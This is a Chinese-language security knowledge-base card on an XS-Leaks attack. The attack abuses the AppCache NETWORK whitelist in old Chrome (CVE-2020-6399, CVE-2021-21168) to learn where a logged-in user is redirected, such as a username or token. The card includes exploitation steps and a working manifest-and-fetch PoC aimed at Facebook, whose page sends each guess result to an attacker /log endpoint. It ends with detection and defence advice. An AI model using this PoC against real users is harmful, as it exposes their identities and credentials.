---
id: web-generic-xs-leaks-appcache-network-field-redirect-target-oracle
title: AppCache NETWORK 白名单 + URL patterns/前缀匹配：泄露跨域跳转后的目标 URL（用户名、token），CVE-2020-6399/CVE-2021-21168
type: scenario
domain: web
path: web/generic/xs-leaks
technique: appcache-network-field-redirect-target-oracle
tags:
- appcache
- xs-leaks
- side-channel
- chrome
- redirect
- url-pattern
- cve
- web
cve:
- CVE-2020-6399
- CVE-2021-21168
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V906
  verified_at: '2026-11-17T14:05:40+08:00'
  notes: 已对照原文#2第2例核对：NETWORK白名单要求跳转后URL也命中，victim+正确redirect则fetch成功、不一致则失败；isPattern(vi*tim)与后续prefix match(https://facebook.com/v)两个Chrome bug分别对应CVE-2020-6399/CVE-2021-21168，与原文顺序一致；PoC fetch与清单与原文一致；未验证点：CVE与单一利用步的逐一对应原文仅笼统标注，卡内已注明
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-appcache-network-field-redirect-target-oracle/
draft: false
kb_aliases:
- AppCache NETWORK oracle
- isPattern URL patterns
- prefix match AppCache
- 跳转目标泄露
- CVE-2020-6399
- CVE-2021-21168
---

## 一句话结论

AppCache 清单的 `NETWORK:` 段是白名单：跨域请求只有在目标 URL 被列入时才被允许，且跳转后的 URL 也必须命中白名单，否则请求失败。攻击者把「受害者 URL + 猜测的跳转目标」写入 NETWORK 段，受害者在登录状态下访问该 URL 后自动跳转，若跳转目标与猜测一致则 fetch 成功、否则失败——由此可 oracle 出跳转后的用户名；Chrome 的 URL patterns（`vi*tim isPattern`）与更简单的前缀匹配（`https://facebook.com/v` 命中 `/victim`）把二进制探测升级为逐字符 oracle（CVE-2020-6399、CVE-2021-21168）。

## 原理

- AppCache 的 `NETWORK:` 段声明允许发起网络请求的 URL 白名单；不在列表中的 URL 访问会被 AppCache 拦截失败。
- 很多站点「登录后访问 `/me`」会 302 到 `/用户名`。把 `https://site/me` 与猜测的 `https://site/<猜测>` 都加入 NETWORK，然后以 `credentials: include`、`no-cors` fetch `/me`：跳转目标与猜测一致 → 成功；不一致（不在白名单）→ 失败。
- 因此页面可以 oracle 出受害者账号的用户名/个人页路径；若跳转目标包含 session token、CSRF token 等，可直接泄露凭证。
- Chrome 遗留的非标准 manifest 特性 `isPattern` 支持通配模式（如 `https://www.facebook.com/vi*tim isPattern`），可对目标做通配匹配；后续又发现 NETWORK 白名单是前缀匹配（`https://facebook.com/v` 可匹配 `https://facebook.com/victim...`），无需 `isPattern` 即可逐字符/逐前缀探测。
- 原文把 URL patterns 与 prefix match 两个浏览器 bug 标为 CVE-2020-6399 与 CVE-2021-21168。

## 触发条件

- 攻击者页面可提供同源 HTML + manifest，受害者使用存在相应行为的旧版 Chrome。
- 目标站点存在与状态相关的跳转，跳转目标可被猜测/逐字符构造，且响应可被 fetch（no-cors 即可）。
- 受害者已登录目标站点且浏览器带凭据发起请求。

## 利用步骤

1. 在攻击者站点放置 attack.html 与 manifest，NETWORK 段写入 `https://target/me` 和一个候选跳转目标（或前缀/通配模式）。
2. attack.html 等 `oncached` 后 fetch `https://target/me`（`mode:'no-cors', credentials:'include'`），成功/失败回传攻击者服务器。
3. 对用户名做字典/二分/逐字符探测：每次更换 NETWORK 中的候选 URL 重新注册清单（或用 `isPattern`/前缀匹配一次覆盖多个候选）。
4. 得到用户名后，若跳转 URL 携带 token/CSRF 等敏感参数，直接构造白名单泄露。
5. 结合 CACHE 字段 oracle 先判断登录状态，再泄漏具体目标。

## PoC

```text
# cache.manifest
CACHE MANIFEST

NETWORK:
https://www.facebook.com/me
https://www.facebook.com/victim
```

```html
<html manifest="cache.manifest">
  <script>
    applicationCache.oncached = () => {
      fetch("https://www.facebook.com/me", {
        mode: "no-cors",
        credentials: "include"
      }).then(() => fetch("/log?guess=match"))
        .catch(() => fetch("/log?guess=miss"));
    };
  </script>
</html>
```

```text
# 通配/前缀变体（旧版 Chrome）：
NETWORK:
https://www.facebook.com/me
https://www.facebook.com/vi*tim isPattern

NETWORK:
https://facebook.com/me
https://facebook.com/v
```

## 变体与关联

- 变体：CACHE 字段 onerror/oncached 判断是否跳转（登录状态 oracle）；本卡 NETWORK 字段泄露跳转目标。
- 关联：与其他 XS-Leaks 跳转/状态探测卡互补；跳转 URL 带 token 时等价于凭证泄露。
- 边界：Chrome 93 移除 AppCache；现代浏览器白名单/跳转策略已修复；目标跳转与猜测结构不一致、或 fetch 受 CORS/凭据限制时无效。

## 检测与防御

- 检测：攻击者域收到携带 oracle 结果的请求；受害者浏览器加载非本站 manifest。
- 防御：升级移除 AppCache；敏感跳转目标避免携带可猜测/敏感参数；对跨站请求返回统一行为；使用 SameSite Cookie 降低带凭据跨站请求。
